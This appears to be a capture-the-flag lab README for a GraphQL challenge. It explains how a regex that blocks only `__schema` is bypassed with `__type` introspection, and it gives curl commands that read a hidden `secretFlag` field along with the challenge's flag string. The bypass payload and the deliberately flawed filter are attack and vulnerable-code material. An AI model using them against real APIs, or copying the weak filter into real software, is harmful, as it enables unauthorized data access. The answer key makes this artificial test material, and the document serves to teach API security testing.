# GraphQL Introspection & Query Abuse — Medium

**Category:** 07-api
**Flag:** `FLAG{graphql_abuse_medium_ok}`

## Objective

`__schema` queries are rejected now. GraphQL has more than one way to
ask "what fields does this type have?"

## Run

```bash
./run.sh   # port 15402
```

## Curl

```bash
curl -s -X POST http://localhost:15402/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ __type(name: \"User\") { fields { name } } }"}'

curl -s -X POST http://localhost:15402/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ user(id: \"1\") { secretFlag } }"}'
```

## The Bug

```js
if (/__schema/i.test(query)) return res.status(400)...;   // 🚨 only blocks one introspection entry point
```

`__type(name: "TypeName")` is a separate, independent introspection
field — it never mentions `__schema` at all, so a filter written
against that one word doesn't touch it. It answers exactly the same
question: what fields does this type have?
